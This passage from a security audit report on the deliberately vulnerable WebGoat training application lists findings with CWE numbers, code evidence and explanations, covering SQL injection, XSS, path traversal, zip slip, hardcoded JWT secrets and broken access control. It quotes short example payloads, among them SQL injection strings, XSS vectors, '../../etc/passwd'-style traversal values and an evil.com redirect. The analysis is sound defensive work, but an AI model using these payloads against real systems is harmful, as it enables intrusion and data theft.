- **Explanation**: When an expired JWT is presented to the `/JWT/refresh/newToken` endpoint, the `ExpiredJwtException` is caught and the user identity is extracted from the expired token's claims. The server then issues a brand-new access token and refresh token. This means an attacker who has obtained an expired (but previously valid) token can indefinitely refresh their session, effectively bypassing token expiration controls. There is no validation that the token was expired within a reasonable grace period, nor any revocation check.

---

### [MEDIUM] Insecure Refresh Token Storage in Unbounded Static List

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:47`
- **CWE**: CWE-549
- **Evidence**:
```java
private static final List<String> validRefreshTokens = new ArrayList<>();
```
- **Explanation**: Valid refresh tokens are stored in a static, unbounded `ArrayList` with no expiration or maximum size. This creates two issues: (1) a memory-exhaustion denial-of-service vector — an attacker can repeatedly call `/JWT/refresh/login` to generate unlimited refresh tokens, growing the list without bound; (2) `ArrayList.contains()` is O(n), so as the list grows, lookup performance degrades, compounding the DoS impact. Additionally, refresh tokens are never invalidated on a time basis, so stolen refresh tokens remain valid indefinitely until explicitly used.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [MEDIUM] Hardcoded JWT Signing Secrets

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-36`
- **CWE**: CWE-798
- **Evidence**:
```java
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
```
- **Explanation**: The JWT signing secrets are hardcoded as a small, publicly visible array of common English words. An attacker who has access to the source code (or who guesses common words) can trivially brute-force the secret used to sign JWTs. With the secret, an attacker can forge arbitrary JWT tokens with any claims (e.g., changing the `username` to `"WebGoat"` to bypass authentication or escalate privileges).

---

### [MEDIUM] Verbose Exception Information Disclosure

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:77`
- **CWE**: CWE-209
- **Evidence**:
```java
    return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
```
- **Explanation**: The raw exception message from JWT parsing/validation failures is returned directly to the user. This can leak internal implementation details such as the JWT library version, the expected key type, specific validation failures (e.g., signature mismatch vs. expired token vs. malformed structure), and internal class names. An attacker can use these details to refine attacks—such as distinguishing between a correctly-structured but incorrectly-signed token and a malformed one, or identifying the exact library and version in use for targeted exploits.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [CRITICAL] Hardcoded JWT Signing Secret

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The JWT signing key is a hardcoded, publicly-known constant (`"victory"`, base64-encoded). An attacker who discovers this value (trivially, from the source code) can forge arbitrary JWT tokens signed with the same key. This enables complete authentication bypass and privilege escalation — for example, crafting a token with `"admin": "true"` to invoke the `resetVotes` endpoint, or impersonating any valid user.

---

### [HIGH] Broken Access Control — Substring Match on Username Allows Impersonation

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-863
- **Evidence**:
```java
private static String validUsers = "TomJerrySylvester";
// ...
if (validUsers.contains(user)) {
```
- **Explanation**: The `validUsers` string is `"TomJerrySylvester"` and the check uses `String.contains()`, which tests for a **substring** rather than an exact match. An attacker can supply any substring of this string (e.g., `"Tom"`, `"Jerry"`, `"Sylvester"`, `"err"`, `"lJe"`, or even a single character like `"o"`) and the login endpoint will issue a valid JWT. This allows impersonation of any user identity without knowing the actual valid usernames. The same flawed check appears at lines 144 and 180.

---

### [HIGH] Missing Authorization — Admin Privilege Escalation via Forged JWT

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:200-206`
- **CWE**: CWE-862
- **Evidence**:
```java
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
Claims claims = (Claims) jwt.getBody();
boolean isAdmin = Boolean.valueOf(String.valueOf(claims.get("admin")));
if (!isAdmin) {
    return failed(this).feedback("jwt-only-admin").build();
} else {
    votes.values().forEach(vote -> vote.reset());
    return success(this).build();
}
```
- **Explanation**: The `resetVotes` endpoint trusts the `"admin"` claim from the JWT without any server-side verification that the claim was legitimately assigned. Since the signing key is hardcoded (line 56), an attacker can forge a token with `"admin": "true"` and gain admin-level access to reset all votes. The login endpoint always sets `"admin": "false"` (line 113), so there is no legitimate path to obtain an admin token — the only way is forgery.

---

### [MEDIUM] JWT Token Without Expiration Claim

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112-119`
- **CWE**: CWE-613
- **Evidence**:
```java
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
claims.put("admin", "false");
claims.put("user", user);
String token =
    Jwts.builder()
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: The issued JWT contains no `exp` (expiration) claim. Once issued, the token is valid indefinitely. If a token is leaked or stolen, it can be replayed forever with no server-side mechanism to expire it. Additionally, the `iat` (issued-at) is set 10 days in the future, which is logically incorrect and may confuse time-based validation in downstream consumers.

---

### [LOW] JWT Parsing Without Algorithm Restriction

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:141`
- **CWE**: CWE-347
- **Evidence**:
```java
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
```
- **Explanation**: The JWT parser does not explicitly restrict the accepted signing algorithm (e.g., via `.require(SignatureAlgorithm.HS512)`). Depending on the jjwt library version, this could allow an attacker to submit a token with `"alg": "none"` or a different algorithm to bypass signature verification. The same pattern appears at lines 177 and 200.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [CRITICAL] SQL Injection via JWT `kid` Header

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
    ResultSet rs =
        connection
            .createStatement()
            .executeQuery(
                "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` (Key ID) value is extracted directly from the attacker-controlled JWT header and concatenated into a SQL query without any sanitization or parameterization. An attacker can craft a JWT with a malicious `kid` value (e.g., `' OR '1'='1` or a UNION-based injection payload) to manipulate the query. This allows:
  1. **Authentication bypass**: By injecting a payload that causes the query to return a known key value, the attacker can forge a valid JWT signature.
  2. **Data exfiltration**: Using UNION-based injection to read arbitrary data from the database.
  3. **Full database compromise**: Depending on database permissions, the attacker may execute arbitrary SQL commands.

  The fix is to use a `PreparedStatement` with parameterized queries instead of string concatenation.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive Information Logged in Reversible Encoding (Log Bleeding)

- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532
- **Evidence**:
```java
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The admin password is written to the application log at startup. Although it is Base64-encoded, Base64 is a reversible encoding—not encryption—so anyone with access to the log files (or log aggregation systems) can trivially decode the password. An attacker who gains read access to log files (via log injection, path traversal, SSRF to internal log endpoints, or simply as an insider threat) can recover the admin credentials. Additionally, the password is stored in plaintext in the `password` field in memory (line 27), making it recoverable via heap dumps or memory inspection.

---

### [LOW] Timing-Unsafe Credential Comparison

- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:43`
- **CWE**: CWE-208
- **Evidence**:
```java
    if (username.equals("Admin") && password.equals(this.password)) {
```
- **Explanation**: `String.equals()` performs a character-by-character comparison that short-circuits on the first mismatch. An attacker can measure response times to determine how many leading characters of the password are correct, progressively recovering the password byte-by-byte through a timing side-channel. A constant-time comparison (e.g., `MessageDigest.isEqual()`) should be used instead.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via Insufficient HTML Sanitization

- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-34`
- **CWE**: CWE-79
- **Evidence**:
```java
    username = username.replace("\n", "<br/>");
    if (username.contains("<p>") || username.contains("<div>")) {
      return failed(this).output("Try to think of something simple ").build();
    }
    if (username.indexOf("<br/>") < username.indexOf("admin")) {
      return success(this).output(username).build();
    }
    return failed(this).output(username).build();
```
- **Explanation**: The `username` parameter is only minimally filtered before being reflected in the response. The code replaces newlines with `<br/>` and blocks only `<p>` and `<div>` tags, but fails to sanitize or encode numerous other HTML elements and attributes. An attacker can inject arbitrary HTML/JavaScript using unblocked tags such as `<img src=x onerror=alert(1)>`, `<svg onload=alert(1)>`, `<iframe>`, `<style>`, `<a>`, `<form>`, `<input>`, etc. Since the `output(username)` value is rendered in the HTTP response (and `@ResponseBody` with `@RestController` may render it as HTML depending on content negotiation), the injected script executes in the victim's browser, enabling session hijacking, credential theft, or actions performed on behalf of the user.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Weak Password Hashing Using Single-Round SHA-256 with Predictable Salt

- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:33`
- **CWE**: CWE-327
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: Passwords are hashed using a single round of SHA-256, which is a fast, general-purpose hash function not designed for password storage. An attacker who obtains the hash can perform high-speed brute-force or dictionary attacks using GPUs (billions of attempts per second). The salt is described as static and predictable, further weakening the protection. A proper password hashing function such as bcrypt, scrypt, or Argon2id should be used instead, as they are intentionally slow and include per-user random salts.

---

### [MEDIUM] Hash Length Extension Vulnerability Due to Naive Concatenation

- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:35`
- **CWE**: CWE-328
- **Evidence**:
```java
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
```
- **Explanation**: The password, salt, and username are concatenated into a single string before hashing with SHA-256. Because SHA-256 is vulnerable to length extension attacks, an attacker who knows the hash output and the structure of the input (which is public here) could potentially craft related inputs that produce the same hash, or extend the message without knowing the password. Using a keyed-hash construction like HMAC, or a dedicated password hashing function, would prevent this class of attack.

---

### [LOW] Sensitive Credential Material (Password) Processed in Memory Without Protection

- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:25`
- **CWE**: CWE-316
- **Evidence**:
```java
this.userHash = genUserHash(user.getUsername(), user.getPassword(), passwordSalt);
```
- **Explanation**: The plaintext password is passed through the `genUserHash` method and concatenated into a `String` object (`salted`). Java `String` objects are immutable and remain in memory until garbage-collected, meaning the plaintext password and the salted combination persist in the heap. An attacker with memory dump access (e.g., via heap dump or core dump) could recover these values. Sensitive data should be handled using `char[]` or `byte[]` that can be explicitly zeroed after use.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing Function Level Access Control on User Listing Endpoints

- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:34`
- **CWE**: CWE-862
- **Evidence**:
```java
  @GetMapping(path = {"access-control/users"})
  public ModelAndView listUsers() {

    ModelAndView model = new ModelAndView();
    model.setViewName("list_users");
    List<User> allUsers = userRepository.findAllUsers();
    model.addObject("numUsers", allUsers.size());
    // add display user objects in place of direct users
    List<DisplayUser> displayUsers = new ArrayList<>();
    for (User user : allUsers) {
      displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
    }
    model.addObject("allUsers", displayUsers);

    return model;
  }
```
- **Explanation**: The `listUsers()` and `usersService()` endpoints (lines 34 and 54) return the full list of all users—including their usernames and password hashes—without any authorization check. Any unauthenticated or low-privileged user can access these endpoints and retrieve sensitive user data. An attacker can simply navigate to `/access-control/users` or issue a GET request with `Accept: application/json` to harvest all credentials for offline cracking.

---

### [HIGH] Missing Function Level Access Control on User Creation Endpoint

- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:81`
- **CWE**: CWE-862
- **Evidence**:
```java
  @PostMapping(
      path = {"access-control/users", "access-control/users-admin-fix"},
      consumes = "application/json",
      produces = "application/json")
  @ResponseBody
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
    } catch (Exception ex) {
      log.error("Error creating new User", ex);
      return null;
    }
```
- **Explanation**: The `addUser()` endpoint is mapped to both the unprotected path `access-control/users` and the admin-only path `access-control/users-admin-fix`, yet it performs **no authorization check whatsoever**. Any user (or even an unauthenticated attacker) can POST a crafted JSON body to create new user accounts—including potentially admin accounts—bypassing the access control that the `users-admin-fix` endpoint is supposed to enforce. This allows privilege escalation by creating a new admin user.

---

### [MEDIUM] Mass Assignment / Unrestricted Object Binding in User Creation

- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:81`
- **CWE**: CWE-915
- **Evidence**:
```java
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
```
- **Explanation**: The `addUser` method directly deserializes the entire request body into a `User` domain object and persists it without filtering or whitelisting fields. An attacker can include sensitive fields in the JSON payload (e.g., `admin: true`, internal roles, or other privileged attributes) that would not normally be settable through the UI. This mass-assignment vulnerability allows an attacker to craft a JSON body that sets the `admin` flag or other privileged properties, escalating their privileges.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open Redirect

- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```java
  @GetMapping("/OpenRedirect/realRedirect")
  public ModelAndView real(@RequestParam("url") String url) {
    // Intentionally vulnerable: no validation
    return new ModelAndView("redirect:" + url);
  }
```
- **Explanation**: The `url` request parameter is taken directly from user input and concatenated into the redirect target with zero validation or allowlisting. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.com` which issues an HTTP 302 redirect to the attacker-controlled site. Because the redirect originates from a trusted domain, the attacker can use this to phish credentials (the user sees a legitimate-looking URL in their browser before being silently redirected), bypass naive URL-based security filters, or chain with other attacks (e.g., OAuth token theft via open redirect). The fix is to validate the parameter against a strict allowlist of permitted destinations or at minimum verify that the URL belongs to the same origin.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path Traversal via Unsanitized `fullName` in File Upload

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter is used directly to construct a `File` object without any sanitization. An attacker can supply a value like `../../../../etc/cron.d/malicious` or `../../../webapps/ROOT/shell.jsp` to write arbitrary files outside the intended upload directory. This enables overwriting application files, deploying web shells, or modifying system configuration files, leading to full server compromise.

---

### [HIGH] Path Traversal via Unsanitized `username` in Directory Creation and Deletion

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
Files.createDirectories(uploadDirectory.toPath());
```
- **Explanation**: The `username` parameter is concatenated directly into a file path without validation. An attacker can supply a value like `../../important-directory` to cause `FileSystemUtils.deleteRecursively()` to delete arbitrary directories on the filesystem, or to create directories in unintended locations. This leads to destructive denial-of-service or can be chained with the file upload vulnerability for broader impact.

---

### [MEDIUM] Path Traversal via Unsanitized `username` in Profile Picture Retrieval

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:103`
- **CWE**: CWE-22
- **Evidence**:
```java
var profilePictureDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
var profileDirectoryFiles = profilePictureDirectory.listFiles();
```
- **Explanation**: The `username` parameter is used to construct a directory path without sanitization. An attacker can traverse outside the intended directory (e.g., `username = "../../"`) to list files in arbitrary directories. While the code filters for image extensions, this still allows an attacker to probe the filesystem structure and potentially read image files from other users' directories or sensitive locations, leading to information disclosure.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [MEDIUM] Path Traversal via Incomplete Input Sanitization

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The sanitization logic uses a single-pass `String.replace("../", "")` to strip directory traversal sequences. This is vulnerable to a **nested payload bypass**: an attacker can supply `....//` as the `fullNameFix` parameter. The inner `../` is removed in the first pass, but the remaining outer characters (`.` + `.` + `/` + `.` + `.` + `/`) reassemble into `../`, allowing the attacker to traverse directories. This can lead to writing files to arbitrary locations on the server's filesystem.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [MEDIUM] Path Traversal via Insufficient Input Validation

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93-101`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The path traversal defense on line 94 inspects the raw query string (`request.getQueryString()`) for `..` and `/`, but the value actually used to construct the file path is obtained via `request.getParameter("id")` on line 99. These two can diverge: an attacker can use HTTP Parameter Pollution (e.g., `?id=1&id=../../etc/passwd%00`) or URL-encoding tricks where the servlet container decodes the parameter differently than the raw query string appears. Additionally, backslash (`\`) is not blocked, which can serve as a path separator on certain platforms. If the traversal succeeds, the check on line 103 (`catPicture.getName().toLowerCase().contains("path-traversal-secret.jpg")`) will match and the server will return the contents of the secret file, leaking sensitive information.

### [LOW] Information Disclosure via Directory Listing in Error Response

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114-118`
- **CWE**: CWE-200
- **Evidence**:
```java
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the requested file does not exist, the server returns a 404 response whose body contains a comma-delimited listing of all files in the parent directory of the resolved path (`catPicture.getParentFile().listFiles()`). An attacker can leverage the path traversal weakness above (or simply supply a crafted `id` that resolves to a different directory) to enumerate the contents of arbitrary directories on the server's filesystem, revealing internal file names and structure that aid further attacks.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip – Arbitrary File Write via Path Traversal in Zip Entry Names

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```java
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The zip entry name (`e.getName()`) is used directly to construct the output file path without any validation or canonicalization. An attacker can craft a zip archive containing entries with names like `../../../../etc/cron.d/malicious` or `../../../path/to/app/file.jsp`. When `new File(tmpZipDirectory.toFile(), e.getName())` resolves the path, the `..` segments cause the file to be written **outside** the intended temporary directory, enabling arbitrary file creation or overwrite on the server's filesystem. This can lead to remote code execution (e.g., writing a JSP webshell, overwriting configuration files, or planting cron jobs).

---

### [MEDIUM] Path Traversal via Unsanitized Original Filename

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: The original filename supplied by the client (`file.getOriginalFilename()`) is used directly in `Path.resolve()` without sanitization. A filename such as `../../../../tmp/evil.zip` would cause the uploaded file to be written outside the temporary directory. While the `.zip` extension check on line 58 limits the file type, an attacker can still write a `.zip` file to an arbitrary location on the filesystem, potentially overwriting existing archives or placing files in sensitive directories.

---

### [LOW] Information Disclosure via Exception Message Leakage

- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:86`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (IOException e) {
    return failed(this).output(e.getMessage()).build();
}
```
- **Explanation**: The raw `IOException` message is returned directly to the client. This can leak internal server filesystem paths, OS-level details, or other implementation specifics that aid an attacker in crafting further exploits (e.g., understanding the directory structure for path traversal attacks).

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via Exception Message

- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:93`
- **CWE**: CWE-79
- **Evidence**:
```java
  private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
```
- **Explanation**: The `cookieValue` is taken directly from the user-supplied cookie and passed to `EncDec.decode()`. If the decoding fails (e.g., due to malformed input), the resulting exception message (`e.getMessage()`) is returned directly in the HTTP response via `.output(e.getMessage())`. If the `EncDec.decode` method includes the invalid input in the exception message (which is common for parsing/decoding errors), an attacker can inject malicious JavaScript payloads into the cookie value. When the response is rendered in the browser, the payload executes, leading to a Reflected XSS vulnerability.

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via Cookie Value in Output

- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:101`
- **CWE**: CWE-79
- **Evidence**:
```java
    return failed(this)
        .feedback("spoofcookie.cookie-login")
        .output(String.format(COOKIE_INFO, cookieUsername, cookieValue))
        .build();
```
- **Explanation**: The raw `cookieValue` (user-supplied cookie) is interpolated directly into the response output string using `String.format(COOKIE_INFO, cookieUsername, cookieValue)`. The `COOKIE_INFO` format string contains HTML tags (`<br />`). If the response is rendered as HTML without proper output encoding, an attacker can craft a malicious cookie value containing JavaScript (e.g., `<script>alert(1)</script>`) that will be reflected and executed in the victim's browser. While the `cookieUsername` must be a valid user for this code path to be reached, the `cookieValue` itself is not validated for HTML safety.

### [LOW] Hardcoded Credentials in Source Code

- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:38`
- **CWE**: CWE-798
- **Evidence**:
```java
  private static final Map<String, String> users =
      Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Usernames and passwords are hardcoded directly in the source code. Anyone with access to the source repository (or anyone who can decompile the application) can read these credentials. In a real application, this would allow an attacker to authenticate as any user without needing to exploit the cookie spoofing vulnerability. While this is part of a deliberate educational exercise (WebGoat), it represents a hardcoded credentials weakness.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [MEDIUM] Weak Encoding Used as Security Control (Spoofed Cookie)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-28`
- **CWE**: CWE-327
- **Evidence**:
```java
  public static String encode(final String value) {
    if (value == null) {
      return null;
    }

    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }
```
- **Explanation**: The `encode` method uses only reversible, non-cryptographic transformations (lowercase conversion, string reversal, hex encoding, Base64 encoding) to "protect" cookie values. These are encoding schemes, not encryption. An attacker who intercepts or observes a cookie value can trivially reverse the process (Base64 decode → hex decode → string reverse → strip salt) to recover the original value. Furthermore, the `SALT` is a static, class-level constant (line 16) that is known in source code, providing no meaningful protection. If this encoding is used to ensure cookie integrity or confidentiality, an attacker can forge arbitrary cookie values by applying the same encoding steps.

### [LOW] Hardcoded Static Salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:16`
- **CWE**: CWE-798
- **Evidence**:
```java
  private static final String SALT = RandomStringUtils.randomAlphabetic(10);
```
- **Explanation**: The salt is generated once at class-loading time and remains constant for the entire application lifetime. While it is randomly generated at startup, it is effectively a single static secret shared across all sessions and all users. If an attacker determines the salt value (e.g., through source code review, as in this educational application, or by observing multiple encoded values), they can forge valid cookie values for any user. A proper implementation would use per-session or per-user unique, unpredictable values and a cryptographic MAC for integrity.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [CRITICAL] SQL Injection via String Concatenation

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
```
- **Explanation**: The `accountName` parameter, originating from the user-supplied `userid_6a` request parameter (line 44), is directly concatenated into a SQL query string without any sanitization, escaping, or use of parameterized queries. An attacker can inject arbitrary SQL by providing crafted input (e.g., `' UNION SELECT ... --`), enabling them to read, modify, or delete any data in the database, or potentially execute administrative operations on the database server.

---

### [MEDIUM] Information Disclosure via Verbose Error Messages

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:59`
- **CWE**: CWE-209
- **Evidence**:
```java
return failed(this)
    .output(this.getClass().getName() + " : " + e.getMessage() + YOUR_QUERY_WAS + query)
    .build();
```
- **Explanation**: When an exception occurs, the application returns the full exception message, internal class name, and the complete SQL query string to the user. An attacker can leverage this to learn the database schema, table names, column names, and query structure, which significantly aids in crafting more effective SQL injection or other attacks. The same pattern is repeated at lines 77, 90, and 105.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [CRITICAL] SQL Injection via String Concatenation

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
```
- **Explanation**: The user-supplied `action_string` parameter (received via `@RequestParam` on line 43) is directly concatenated into a SQL query without any sanitization or use of parameterized queries. An attacker can inject arbitrary SQL through the `action_string` parameter (e.g., `' OR 1=1 --`) to read, modify, or delete database contents, or potentially execute administrative operations on the database.

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via Exception Messages

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output(
        "<span class='feedback-negative'>"
            + e.getMessage()
            + "</span><br>"
            + output.toString())
    .build();
```
- **Explanation**: The `SQLException` message (line 79) and the generic exception message (line 91) are embedded directly into an HTML response wrapped in a `<span>` tag without any HTML encoding or escaping. An attacker can craft a SQL injection payload that causes the database to return an error message containing attacker-controlled content (e.g., via `EXTRACTVALUE` or `UPDATEXML` error-based techniques in MySQL, or similar in other databases). This reflected content is then rendered as HTML in the victim's browser, enabling XSS attacks such as session hijacking or credential theft.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [CRITICAL] SQL Injection via String Concatenation

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java`:45
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: The `accountName` parameter (derived from the user-supplied `userid` request parameter) is concatenated directly into the SQL query string without parameterization or sanitization. Although `login_count` is safely bound via a `PreparedStatement` placeholder (`?`), the `accountName` value is injected as raw SQL. An attacker can supply a crafted `userid` value (e.g., `1 OR 1=1`) to alter the query's logic, extract arbitrary data from the database, bypass authentication checks, or potentially execute destructive SQL commands. The query result is then rendered back to the user (line 75), enabling data exfiltration.

---

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via Unescaped Error Output

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java`:57
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output(
        "Could not parse: "
            + login_count
            + " to a number"
            + "<br> Your query was: "
            + queryString.replace("?", login_count))
    .build();
```
